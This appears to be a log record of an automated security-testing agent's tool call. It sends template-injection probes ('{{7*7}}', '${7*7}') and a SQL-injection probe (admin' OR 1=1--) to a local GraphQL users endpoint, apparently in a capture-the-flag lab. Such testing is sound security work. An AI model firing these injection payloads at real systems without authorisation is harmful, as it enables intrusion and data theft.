# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"inj_ssti_moustache","params":{"body":"{\"query\":\"query { users(search: \\\"{{7*7}}\\\", options: \\\"{}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"模板注入对照：search 传 {{7*7}}，检查是否回显 49","tool_name":"do_http_request"},{"identifier":"inj_ssti_dollar","params":{"body":"{\"query\":\"query { users(search: \\\"${7*7}\\\", options: \\\"{}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"模板注入对照：search 传 ${7*7}，检查是否回显 49","tool_name":"do_http_request"},{"identifier":"inj_sql_quote","params":{"body":"{\"query\":\"query { users(search: \\\"admin' OR 1=1--\\\", options: \\\"{}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"SQL 注入对照：search 传 admin' OR 1=1--，观察是否出现 SQL 报错或记录数变化","tool_name":"do_http_request"}]}
```

